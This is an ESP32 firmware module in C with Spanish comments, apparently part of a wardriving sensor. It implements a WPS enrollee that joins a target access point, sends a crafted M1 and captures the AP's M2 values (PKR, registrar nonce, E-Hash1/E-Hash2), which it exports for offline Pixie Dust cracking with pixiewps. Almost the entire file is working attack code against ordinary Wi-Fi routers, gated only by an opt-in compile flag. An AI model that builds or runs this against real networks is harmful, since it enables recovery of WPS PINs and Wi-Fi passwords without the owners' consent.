/*
 * wps_enrollee — Enrollee WPS crudo (EXPERIMENTAL, opt-in Red Team).
 *
 * Convierte al sensor en el ENROLLEE de un intercambio WPS contra un AP
 * objetivo y exporta el material necesario para pixiewps offline:
 *
 *   1. Asociación al AP objetivo mediante el driver (auth open + assoc), con
 *      SSID/BSSID/canal del objetivo y contraseña vacía: el 802.11 pide solo
 *      ESS + Privacy y el AP deja asociar sin clave (WPS va por EAPOL).
 *   2. EAPOL-Start → EAP-Request/Identity → EAP-Response/Identity
 *      ("WFA-SimpleConfig-Enrollee-1-0").
 *   3. EAP-Request/Expanded(WSC_Start) → EAP-Response/Expanded(M1) con
 *      PKE = 2^d mod p (DH grupo 5, RFC 3526) y nonce_e aleatorio.
 *   4. RX del M2 del AP → Registrar Nonce, PKR, E-Hash1/E-Hash2, UUID-R.
 *   5. Deauth propio, restauración del hotspot y reconexión gestionada por
 *      wifi_mgr.
 *
 * ¿Por qué no se envían Auth/Assoc crudas? `esp_wifi_80211_tx()` solo admite
 * beacon / probe req / probe resp / action y tramas de datos no-QoS en
 * ESP-IDF v6.1, así que la asociación se delega al driver (soportado) y solo
 * se inyectan las tramas EAPOL, que sí son datos no-QoS.
 *
 * Todos los builders siguen el orden de atributos de hostap
 * (wpa_supplicant/src/wps/wps_attr_build.c) para que el AP acepte el M1.
 *
 * Con CONFIG_WARDRIVE_WPS_ENROLLEE_ENABLE=n el módulo compila solo stubs.
 */

#include "wps_enrollee.h"

#if CONFIG_WARDRIVE_WPS_ENROLLEE_ENABLE

#include <string.h>

#include "esp_log.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/queue.h"
#include "freertos/task.h"
#include "mbedtls/bignum.h"

#include "wifi_mgr.h"

static const char *TAG = "WPS_ENR";

/* ---------- Constantes WSC (wps_defs.h de hostap) ---------- */

#define WSC_ATTR_VERSION          0x104A
#define WSC_ATTR_MSG_TYPE         0x1022
#define WSC_ATTR_UUID_E           0x1047
#define WSC_ATTR_UUID_R           0x1048
#define WSC_ATTR_MAC_ADDR         0x1020
#define WSC_ATTR_ENROLLEE_NONCE   0x101A
#define WSC_ATTR_REGISTRAR_NONCE  0x1039
#define WSC_ATTR_PUBLIC_KEY       0x1032
#define WSC_ATTR_AUTH_TYPE_FLAGS  0x1004
#define WSC_ATTR_ENCR_TYPE_FLAGS  0x1010
#define WSC_ATTR_CONN_TYPE_FLAGS  0x100D
#define WSC_ATTR_CONFIG_METHODS   0x1008
#define WSC_ATTR_WPS_STATE        0x1044
#define WSC_ATTR_RF_BANDS         0x103C
#define WSC_ATTR_ASSOC_STATE      0x1002
#define WSC_ATTR_DEV_NAME         0x1011
#define WSC_ATTR_PRIMARY_DEV_TYPE 0x1054
#define WSC_ATTR_DEV_PASSWORD_ID  0x1012
#define WSC_ATTR_CONFIG_ERROR     0x1009
#define WSC_ATTR_OS_VERSION       0x102D
#define WSC_ATTR_E_HASH1          0x1014
#define WSC_ATTR_E_HASH2          0x1015

#define WSC_MSG_M1   0x04
#define WSC_MSG_M2   0x05

#define WSC_VERSION_1_0        0x10
#define WSC_STATE_NOT_CFG      0x01
#define WSC_CFG_NO_ERROR       0x0000
#define DEV_PW_DEFAULT         0x0000
#define WPS_CONFIG_DISPLAY_PBC 0x0088  /* Display + PushButton */

#define EAP_TYPE_IDENTITY 1
#define EAP_TYPE_EXPANDED 254
#define EAP_CODE_REQUEST  1

/* Op-Codes EAP-WSC (src/wps/wps.h de hostap) */
#define WSC_OP_START    0x01
#define WSC_OP_NACK     0x03
#define WSC_OP_MSG      0x04

/* DH grupo 5 (RFC 3526, 1536 bits), g=2 — igual que pixiewps/hostap. */
static const uint8_t k_dh_p[WPS_PKEY_LEN] = {
    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xC9,0x0F,0xDA,0xA2,0x21,0x68,0xC2,0x34,
    0xC4,0xC6,0x62,0x8B,0x80,0xDC,0x1C,0xD1,0x29,0x02,0x4E,0x08,0x8A,0x67,0xCC,0x74,
    0x02,0x0B,0xBE,0xA6,0x3B,0x13,0x9B,0x22,0x51,0x4A,0x08,0x79,0x8E,0x34,0x04,0xDD,
    0xEF,0x95,0x19,0xB3,0xCD,0x3A,0x43,0x1B,0x30,0x2B,0x0A,0x6D,0xF2,0x5F,0x14,0x37,
    0x4F,0xE1,0x35,0x6D,0x6D,0x51,0xC2,0x45,0xE4,0x85,0xB5,0x76,0x62,0x5E,0x7E,0xC6,
    0xF4,0x4C,0x42,0xE9,0xA6,0x37,0xED,0x6B,0x0B,0xFF,0x5C,0xB6,0xF4,0x06,0xB7,0xED,
    0xEE,0x38,0x6B,0xFB,0x5A,0x89,0x9F,0xA5,0xAE,0x9F,0x24,0x11,0x7C,0x4B,0x1F,0xE6,
    0x49,0x28,0x66,0x51,0xEC,0xE4,0x5B,0x3D,0xC2,0x00,0x7C,0xB8,0xA1,0x63,0xBF,0x05,
    0x98,0xDA,0x48,0x36,0x1C,0x55,0xD3,0x9A,0x69,0x16,0x3F,0xA8,0xFD,0x24,0xCF,0x5F,
    0x83,0x65,0x5D,0x23,0xDC,0xA3,0xAD,0x96,0x1C,0x62,0xF3,0x56,0x20,0x85,0x52,0xBB,
    0x9E,0xD5,0x29,0x07,0x70,0x96,0x96,0x6D,0x67,0x0C,0x35,0x4E,0x4A,0xBC,0x98,0x04,
    0xF1,0x74,0x6C,0x08,0xCA,0x23,0x73,0x27,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
};

/* ---------- Estado ---------- */

static QueueHandle_t s_req_queue;
static wps_capture_res_t s_result;
static volatile bool s_busy;

/* Último EAP-Request visto (EAP: code,id,len,type,...). */
static uint8_t s_eap_req[600];
static volatile uint16_t s_eap_req_len;

/* Datos de la sesión activa (tap RX → service). */
static struct {
    uint8_t bssid[6];
    uint8_t pkr[WPS_PKEY_LEN];
    uint8_t nonce_r[WPS_NONCE_LEN];
    uint8_t uuid_r[WPS_UUID_LEN];
    uint8_t ehash1[WPS_HASH_LEN];
    uint8_t ehash2[WPS_HASH_LEN];
    bool have_pkr, have_nonce_r, have_uuid_r, have_hash1, have_hash2;
    bool m2_seen;
} s_sess;

static uint8_t s_our_mac[6];

/* ---------- DH: PKE = 2^d mod p ---------- */

static bool dh_generate(uint8_t pke_out[WPS_PKEY_LEN], uint8_t priv_out[WPS_PKEY_LEN])
{
    mbedtls_mpi p, g, d, pke;
    mbedtls_mpi_init(&p); mbedtls_mpi_init(&g);
    mbedtls_mpi_init(&d); mbedtls_mpi_init(&pke);

    bool ok = false;
    uint8_t rnd[48]; /* exponente de 384 bits: suficiente y rápido en RISC-V */
    do {
        esp_fill_random(rnd, sizeof(rnd));
        rnd[0] |= 0x01;
        if (mbedtls_mpi_read_binary(&p, k_dh_p, sizeof(k_dh_p)) != 0) break;
        if (mbedtls_mpi_lset(&g, 2) != 0) break;
        if (mbedtls_mpi_read_binary(&d, rnd, sizeof(rnd)) != 0) break;
        if (mbedtls_mpi_exp_mod(&pke, &g, &d, &p, NULL) != 0) break;
        if (mbedtls_mpi_write_binary(&pke, pke_out, WPS_PKEY_LEN) != 0) break;
        memset(priv_out, 0, WPS_PKEY_LEN);
        if (mbedtls_mpi_write_binary(&d, priv_out + (WPS_PKEY_LEN - sizeof(rnd)),
                                     sizeof(rnd)) != 0) break;
        ok = true;
    } while (0);

    mbedtls_mpi_free(&p); mbedtls_mpi_free(&g);
    mbedtls_mpi_free(&d); mbedtls_mpi_free(&pke);
    return ok;
}

/* ---------- Builders TLV ---------- */

typedef struct {
    uint8_t *buf;
    size_t cap, len;
} tlv_writer_t;

static bool tlv_put(tlv_writer_t *w, uint16_t id, const void *data, uint16_t len)
{
    if (w->len + 4 + len > w->cap) {
        return false;
    }
    w->buf[w->len++] = (uint8_t)(id >> 8);
    w->buf[w->len++] = (uint8_t)(id & 0xFF);
    w->buf[w->len++] = (uint8_t)(len >> 8);
    w->buf[w->len++] = (uint8_t)(len & 0xFF);
    memcpy(w->buf + w->len, data, len);
    w->len += len;
    return true;
}

static bool tlv_put_u8(tlv_writer_t *w, uint16_t id, uint8_t v)
{
    return tlv_put(w, id, &v, 1);
}

static bool tlv_put_be16(tlv_writer_t *w, uint16_t id, uint16_t v)
{
    uint8_t b[2] = { (uint8_t)(v >> 8), (uint8_t)(v & 0xFF) };
    return tlv_put(w, id, b, 2);
}

/* ---------- EAPOL sobre trama de datos no-QoS (soportado por el driver) ---------- */

/*
 * EAPOL-Encapsulated-Packet: trama Data ToDS + LLC/SNAP AA-AA-03 + 0x888E.
 *
 * Se usa en_sys_seq = true porque la estación está asociada: el driver exige
 * su propio contador de secuencia en ese estado (ver esp_wifi_80211_tx()).
 */
static void tx_eapol(const uint8_t *body, uint16_t body_len)
{
    uint8_t f[768];
    size_t p = 0;

    f[p++] = 0x08; f[p++] = 0x01;               /* Data, ToDS */
    f[p++] = 0x00; f[p++] = 0x00;               /* duration */
    memcpy(f + p, s_sess.bssid, 6); p += 6;     /* addr1 = AP (DA) */
    memcpy(f + p, s_our_mac, 6); p += 6;        /* addr2 = STA (SA) */
    memcpy(f + p, s_sess.bssid, 6); p += 6;     /* addr3 = BSSID */
    f[p++] = 0x00; f[p++] = 0x00;               /* seq_ctrl: lo rellena el driver */
    f[p++] = 0xAA; f[p++] = 0xAA; f[p++] = 0x03;
    f[p++] = 0x00; f[p++] = 0x00; f[p++] = 0x00;
    f[p++] = 0x88; f[p++] = 0x8E;
    memcpy(f + p, body, body_len); p += body_len;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, f, (int)p, true);
    if (err != ESP_OK) {
        ESP_LOGW(TAG, "EAPOL TX rechazado: %s", esp_err_to_name(err));
    }
}

static void tx_eapol_start(void)
{
    uint8_t b[4] = { 0x02, 0x01, 0x00, 0x00 }; /* EAPOL v2, Start, len 0 */
    tx_eapol(b, sizeof(b));
}

/*
 * EAP-Response: EAPOL(4) + EAP(4) + [Expanded: OUI(3)+Type(4)+OpCode(1)+Flags(1)]
 * + data. El Length de EAPOL y de EAP coinciden (RFC 3748: el EAPOL length
 * incluye solo el paquete EAP).
 */
static void tx_eap_resp(uint8_t eap_id, uint8_t eap_type,
                        const uint8_t *data, uint16_t data_len)
{
    uint8_t b[700];
    bool expanded = (eap_type == EAP_TYPE_EXPANDED);
    uint16_t payload = (uint16_t)((expanded ? 9 : 0) + data_len);
    uint16_t eap_len = (uint16_t)(4 + payload);   /* code + id + length + type */
    size_t p = 0;

    b[p++] = 0x02;                                /* EAPOL: EAP packet */
    b[p++] = 0x02;                                /* EAPOL version 2 */
    b[p++] = (uint8_t)(eap_len >> 8); b[p++] = (uint8_t)(eap_len & 0xFF);
    b[p++] = 0x02;                                /* EAP code = Response */
    b[p++] = eap_id;
    b[p++] = (uint8_t)(eap_len >> 8); b[p++] = (uint8_t)(eap_len & 0xFF);
    b[p++] = eap_type;
    if (expanded) {
        b[p++] = 0x00; b[p++] = 0x37; b[p++] = 0x2A;                /* OUI WFA */
        b[p++] = 0x00; b[p++] = 0x00; b[p++] = 0x00; b[p++] = 0x01; /* Type WSC */
        b[p++] = WSC_OP_MSG;                                        /* Op-Code */
        b[p++] = 0x00;                                              /* Flags */
    }
    memcpy(b + p, data, data_len); p += data_len;
    tx_eapol(b, (uint16_t)p);
}

/*
 * M1 con el MISMO orden de atributos que hostap (wps_attr_build.c):
 * version, msg_type, uuid_e, mac_addr, nonce_e, public_key, auth, encr, conn,
 * config_methods, wps_state, device_attrs, rf_bands, assoc_state,
 * dev_password_id, config_error, os_version.
 */
static bool tx_m1(const uint8_t pke[WPS_PKEY_LEN])
{
    uint8_t tlv[420];
    tlv_writer_t w = { .buf = tlv, .cap = sizeof(tlv), .len = 0 };
    uint8_t os_ver[4]     = { 0x80, 0x00, 0x00, 0x10 };                     /* v1.0 */
    uint8_t dev_type[8]   = { 0x00, 0x01, 0x00, 0x50, 0xF2, 0x04, 0x00, 0x01 }; /* PC */
    static const char dev_name[] = "ESP32-Sensor";

    if (!tlv_put_u8(&w, WSC_ATTR_VERSION, WSC_VERSION_1_0)) return false;
    if (!tlv_put_u8(&w, WSC_ATTR_MSG_TYPE, WSC_MSG_M1)) return false;
    if (!tlv_put(&w, WSC_ATTR_UUID_E, s_result.uuid_e, WPS_UUID_LEN)) return false;
    if (!tlv_put(&w, WSC_ATTR_MAC_ADDR, s_our_mac, 6)) return false;
    if (!tlv_put(&w, WSC_ATTR_ENROLLEE_NONCE, s_result.nonce_e, WPS_NONCE_LEN)) return false;
    if (!tlv_put(&w, WSC_ATTR_PUBLIC_KEY, pke, WPS_PKEY_LEN)) return false;
    if (!tlv_put_be16(&w, WSC_ATTR_AUTH_TYPE_FLAGS, 0x0020)) return false; /* WPA2PSK */
    if (!tlv_put_be16(&w, WSC_ATTR_ENCR_TYPE_FLAGS, 0x0008)) return false; /* AES */
    if (!tlv_put_be16(&w, WSC_ATTR_CONN_TYPE_FLAGS, 0x0001)) return false; /* ESS */
    if (!tlv_put_be16(&w, WSC_ATTR_CONFIG_METHODS, WPS_CONFIG_DISPLAY_PBC)) return false;
    if (!tlv_put_u8(&w, WSC_ATTR_WPS_STATE, WSC_STATE_NOT_CFG)) return false;
    if (!tlv_put(&w, WSC_ATTR_PRIMARY_DEV_TYPE, dev_type, sizeof(dev_type))) return false;
    if (!tlv_put(&w, WSC_ATTR_DEV_NAME, dev_name, (uint16_t)(sizeof(dev_name) - 1))) return false;
    if (!tlv_put_u8(&w, WSC_ATTR_RF_BANDS, 0x03)) return false;            /* 2.4/5 GHz */
    if (!tlv_put_be16(&w, WSC_ATTR_ASSOC_STATE, 0x0000)) return false;
    if (!tlv_put_be16(&w, WSC_ATTR_DEV_PASSWORD_ID, DEV_PW_DEFAULT)) return false;
    if (!tlv_put_be16(&w, WSC_ATTR_CONFIG_ERROR, WSC_CFG_NO_ERROR)) return false;
    if (!tlv_put(&w, WSC_ATTR_OS_VERSION, os_ver, sizeof(os_ver))) return false;

    /* Replicar el Identifier del último EAP-Request. */
    uint8_t eap_id = (s_eap_req_len >= 6) ? s_eap_req[5] : 0;
    tx_eap_resp(eap_id, EAP_TYPE_EXPANDED, tlv, (uint16_t)w.len);
    return true;
}

/* ---------- Parseo del M2 ---------- */

/* Recorre TLVs WSC (BE16 id, BE16 len) y copia los atributos de interés. */
static void parse_m2(const uint8_t *tlvs, uint16_t len)
{
    uint16_t pos = 0;
    while (pos + 4 <= len) {
        uint16_t id   = (uint16_t)((tlvs[pos] << 8) | tlvs[pos + 1]);
        uint16_t alen = (uint16_t)((tlvs[pos + 2] << 8) | tlvs[pos + 3]);
        const uint8_t *val = tlvs + pos + 4;

        if ((uint32_t)pos + 4 + alen > len) {
            break;
        }
        switch (id) {
            case WSC_ATTR_PUBLIC_KEY:
                if (alen == WPS_PKEY_LEN) {
                    memcpy(s_sess.pkr, val, WPS_PKEY_LEN);
                    s_sess.have_pkr = true;
                }
                break;
            case WSC_ATTR_REGISTRAR_NONCE:
                if (alen == WPS_NONCE_LEN) {
                    memcpy(s_sess.nonce_r, val, WPS_NONCE_LEN);
                    s_sess.have_nonce_r = true;
                }
                break;
            case WSC_ATTR_UUID_R:
                if (alen == WPS_UUID_LEN) {
                    memcpy(s_sess.uuid_r, val, WPS_UUID_LEN);
                    s_sess.have_uuid_r = true;
                }
                break;
            case WSC_ATTR_E_HASH1:
                if (alen == WPS_HASH_LEN) {
                    memcpy(s_sess.ehash1, val, WPS_HASH_LEN);
                    s_sess.have_hash1 = true;
                }
                break;
            case WSC_ATTR_E_HASH2:
                if (alen == WPS_HASH_LEN) {
                    memcpy(s_sess.ehash2, val, WPS_HASH_LEN);
                    s_sess.have_hash2 = true;
                }
                break;
            case WSC_ATTR_MSG_TYPE:
                if (alen == 1 && val[0] == WSC_MSG_M2) {
                    s_sess.m2_seen = true;
                }
                break;
            default:
                break;
        }
        pos = (uint16_t)(pos + 4 + alen);
    }
}

/* ---------- Sesión ---------- */

/* Vuelve a la configuración del hotspot para que wifi_mgr reconecte. */
static void restaurar_hotspot(void)
{
    wifi_config_t cfg = { 0 };
    strlcpy((char *)cfg.sta.ssid, CONFIG_WARDRIVE_WIFI_SSID, sizeof(cfg.sta.ssid));
    strlcpy((char *)cfg.sta.password, CONFIG_WARDRIVE_WIFI_PASS, sizeof(cfg.sta.password));
    cfg.sta.scan_method = WIFI_ALL_CHANNEL_SCAN;
    cfg.sta.sort_method = WIFI_CONNECT_AP_BY_SIGNAL;
    cfg.sta.threshold.authmode = WIFI_AUTH_WPA2_PSK;
    esp_wifi_disconnect();
    esp_wifi_set_config(WIFI_IF_STA, &cfg);
    esp_wifi_connect();
}

static void sesion_terminar(const char *status, bool ok)
{
    strlcpy(s_result.status, status, sizeof(s_result.status));
    s_result.ok = ok;
    s_result.valid = true;
    restaurar_hotspot();
    s_busy = false;
    ESP_LOGW(TAG, "Sesión WPS: %s (ok=%d)", s_result.status, (int)s_result.ok);
}

static void ejecutar_sesion(const wps_capture_req_t *req)
{
    memset(&s_sess, 0, sizeof(s_sess));
    memcpy(s_sess.bssid, req->bssid, 6);
    s_eap_req_len = 0;

    memset(&s_result, 0, sizeof(s_result));
    memcpy(s_result.bssid, req->bssid, 6);
    memcpy(s_result.ssid, req->ssid, sizeof(s_result.ssid));
    esp_fill_random(s_result.uuid_e, WPS_UUID_LEN);
    esp_fill_random(s_result.nonce_e, WPS_NONCE_LEN);
    strlcpy(s_result.status, "running", sizeof(s_result.status));
    esp_wifi_get_mac(WIFI_IF_STA, s_our_mac);
    memcpy(s_result.sta_mac, s_our_mac, 6);

    uint8_t pke[WPS_PKEY_LEN];
    uint8_t priv[WPS_PKEY_LEN];
    if (!dh_generate(pke, priv)) {
        sesion_terminar("dh_error", false);
        return;
    }
    memcpy(s_result.pke, pke, WPS_PKEY_LEN);
    memcpy(s_result.pk_priv, priv, WPS_PKEY_LEN);

    /* 1) Asociación al objetivo delegada al driver (sin clave). */
    esp_wifi_disconnect();
    vTaskDelay(pdMS_TO_TICKS(80));

    wifi_config_t cfg = { 0 };
    memcpy(cfg.sta.ssid, req->ssid, (req->ssid_len > 32) ? 32 : req->ssid_len);
    cfg.sta.password[0] = '\0';          /* WPS: asociación sin clave */
    cfg.sta.bssid_set = 1;
    memcpy(cfg.sta.bssid, req->bssid, 6);
    cfg.sta.channel = req->channel;
    cfg.sta.scan_method = WIFI_FAST_SCAN;
    cfg.sta.threshold.authmode = WIFI_AUTH_OPEN;
    if (esp_wifi_set_config(WIFI_IF_STA, &cfg) != ESP_OK) {
        sesion_terminar("cfg_error", false);
        return;
    }
    if (esp_wifi_connect() != ESP_OK) {
        sesion_terminar("connect_error", false);
        return;
    }

    /* Esperar asociación (el evento lo gestiona wifi_mgr; aquí sondeamos). */
    int64_t t0 = esp_timer_get_time();
    const int64_t limite_us = (int64_t)CONFIG_WARDRIVE_WPS_ENROLLEE_TIMEOUT_S * 1000000LL;

    while ((esp_timer_get_time() - t0) < 2000000LL) {
        wifi_ap_record_t ap;
        if (esp_wifi_sta_get_ap_info(&ap) == ESP_OK &&
            memcmp(ap.bssid, req->bssid, 6) == 0) {
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(50));
    }

    wifi_ap_record_t ap = { 0 };
    if (esp_wifi_sta_get_ap_info(&ap) != ESP_OK || memcmp(ap.bssid, req->bssid, 6) != 0) {
        sesion_terminar("timeout_assoc", false);
        return;
    }
    esp_wifi_get_mac(WIFI_IF_STA, s_our_mac);

    /* 2) EAPOL-Start → Identity → M1; esperar M2. */
    tx_eapol_start();
    t0 = esp_timer_get_time();

    bool identity_sent = false;
    bool m1_sent = false;
    while ((esp_timer_get_time() - t0) < limite_us) {
        if (s_eap_req_len >= 6) {
            uint8_t eap_type = s_eap_req[4];
            uint8_t eap_id = s_eap_req[5];
            if (!identity_sent && eap_type == EAP_TYPE_IDENTITY) {
                tx_eap_resp(eap_id, EAP_TYPE_IDENTITY,
                            (const uint8_t *)"WFA-SimpleConfig-Enrollee-1-0",
                            sizeof("WFA-SimpleConfig-Enrollee-1-0") - 1);
                identity_sent = true;
            } else if (!m1_sent && eap_type == EAP_TYPE_EXPANDED &&
                       s_eap_req_len > 10 && s_eap_req[9] == WSC_OP_START) {
                tx_m1(pke);
                m1_sent = true;
            }
        }
        if (s_sess.m2_seen) {
            break;
        }
        if (s_result.status[0] == 'n' && s_result.status[1] == 'a') { /* "nack" */
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(20));
    }

    if (s_sess.m2_seen && s_sess.have_pkr && s_sess.have_nonce_r) {
        memcpy(s_result.pkr, s_sess.pkr, WPS_PKEY_LEN);
        memcpy(s_result.nonce_r, s_sess.nonce_r, WPS_NONCE_LEN);
        memcpy(s_result.ehash1, s_sess.ehash1, WPS_HASH_LEN);
        memcpy(s_result.ehash2, s_sess.ehash2, WPS_HASH_LEN);
        sesion_terminar("m2_ok", true);
    } else if (s_sess.m2_seen) {
        sesion_terminar("m2_incomplete", false);
    } else if (s_result.status[0] == 'n' && s_result.status[1] == 'a') {
        sesion_terminar("nack", false);
    } else if (!identity_sent) {
        sesion_terminar("timeout_eap", false);
    } else {
        sesion_terminar("timeout_m2", false);
    }
}

/* ---------- API pública ---------- */

void wps_enrollee_init(void)
{
    memset(&s_result, 0, sizeof(s_result));
    memset(&s_sess, 0, sizeof(s_sess));
    s_req_queue = xQueueCreate(2, sizeof(wps_capture_req_t));
    if (s_req_queue == NULL) {
        ESP_LOGE(TAG, "Sin memoria para la cola WPS");
        return;
    }
    esp_wifi_get_mac(WIFI_IF_STA, s_our_mac);
    ESP_LOGW(TAG, "Enrollee WPS ACTIVO (opt-in Red Team). MAC %02X:%02X:%02X:%02X:%02X:%02X",
             s_our_mac[0], s_our_mac[1], s_our_mac[2],
             s_our_mac[3], s_our_mac[4], s_our_mac[5]);
}

bool wps_enrollee_request(const wps_capture_req_t *req)
{
    if (s_req_queue == NULL || req == NULL) {
        return false;
    }
    if (s_busy) {
        ESP_LOGW(TAG, "Sesión WPS en curso: petición rechazada");
        return false;
    }
    if (xQueueSend(s_req_queue, req, 0) != pdTRUE) {
        return false;
    }
    s_busy = true;
    return true;
}

void wps_enrollee_service(void)
{
    if (s_req_queue == NULL) {
        return;
    }
    wps_capture_req_t req;
    if (xQueueReceive(s_req_queue, &req, 0) == pdTRUE) {
        s_busy = true;
        ejecutar_sesion(&req);
    }
}

const wps_capture_res_t *wps_enrollee_result(void)
{
    return s_result.valid ? &s_result : NULL;
}

void wps_enrollee_result_consume(void)
{
    s_result.valid = false;
}

/*
 * Tap de tramas RX: lo invoca promisc.c para cada trama recibida. Solo
 * procesa lo relevante durante una sesión (EAP-Request y M2 del AP objetivo).
 * No altera el JSONL del escaneo.
 */
void wps_enrollee_rx_tap(const uint8_t *frame, uint16_t len, uint8_t channel)
{
    (void)channel;
    if (!s_busy || frame == NULL || len < 24 + 8 + 4) {
        return;
    }

    uint8_t fc0 = frame[0];
    uint8_t type = (fc0 >> 2) & 0x03;
    if (type != 0x02) {                 /* solo tramas de datos (EAPOL) */
        return;
    }

    /* Solo del AP objetivo (addr1 o addr2). */
    if (memcmp(frame + 4, s_sess.bssid, 6) != 0 &&
        memcmp(frame + 10, s_sess.bssid, 6) != 0) {
        return;
    }

    bool tods   = (frame[1] & 0x01) != 0;
    bool fromds = (frame[1] & 0x02) != 0;
    uint16_t hdr_len = 24;
    if (tods && fromds) {
        hdr_len = 30;                   /* WDS, 4 direcciones */
    } else if ((frame[1] & 0x80) != 0) {
        hdr_len = 26;                   /* QoS data */
    }
    if (len < hdr_len + 8) {
        return;
    }

    const uint8_t *llc = frame + hdr_len;
    if (llc[0] != 0xAA || llc[1] != 0xAA || llc[2] != 0x03 ||
        llc[6] != 0x88 || llc[7] != 0x8E) {
        return;
    }

    const uint8_t *eapol = llc + 8;
    uint16_t eapol_len = (uint16_t)(len - hdr_len - 8);
    if (eapol_len < 4 || eapol[1] != 0x00) { /* 0x00 = EAP packet */
        return;
    }

    const uint8_t *eap = eapol + 4;
    uint16_t eap_len = (uint16_t)(eapol_len - 4);
    if (eap_len < 5 || eap[0] != EAP_CODE_REQUEST) {
        return;
    }

    /* Guardar el EAP-Request (Identifier en eap[1], Type en eap[4]). */
    uint16_t copia = (eap_len > sizeof(s_eap_req)) ? (uint16_t)sizeof(s_eap_req) : eap_len;
    memcpy(s_eap_req, eap, copia);
    s_eap_req_len = copia;

    /* Expanded-WSC → Op-Code en eap[9] (OUI 3 + Type 4 + OpCode 1 + Flags 1). */
    if (eap[4] == EAP_TYPE_EXPANDED && eap_len > 10 &&
        eap[5] == 0x00 && eap[6] == 0x37 && eap[7] == 0x2A) {
        uint8_t op = eap[9];
        if (op == WSC_OP_MSG) {
            parse_m2(eap + 10, (uint16_t)(eap_len - 10));
        } else if (op == WSC_OP_NACK) {
            strlcpy(s_result.status, "nack", sizeof(s_result.status));
        }
    }
}

#else /* !CONFIG_WARDRIVE_WPS_ENROLLEE_ENABLE: stubs inertes */

void wps_enrollee_init(void) {}
bool wps_enrollee_request(const wps_capture_req_t *req) { (void)req; return false; }
void wps_enrollee_service(void) {}
const wps_capture_res_t *wps_enrollee_result(void) { return NULL; }
void wps_enrollee_result_consume(void) {}
void wps_enrollee_rx_tap(const uint8_t *frame, uint16_t len, uint8_t channel)
{
    (void)frame; (void)len; (void)channel;
}

#endif /* CONFIG_WARDRIVE_WPS_ENROLLEE_ENABLE */
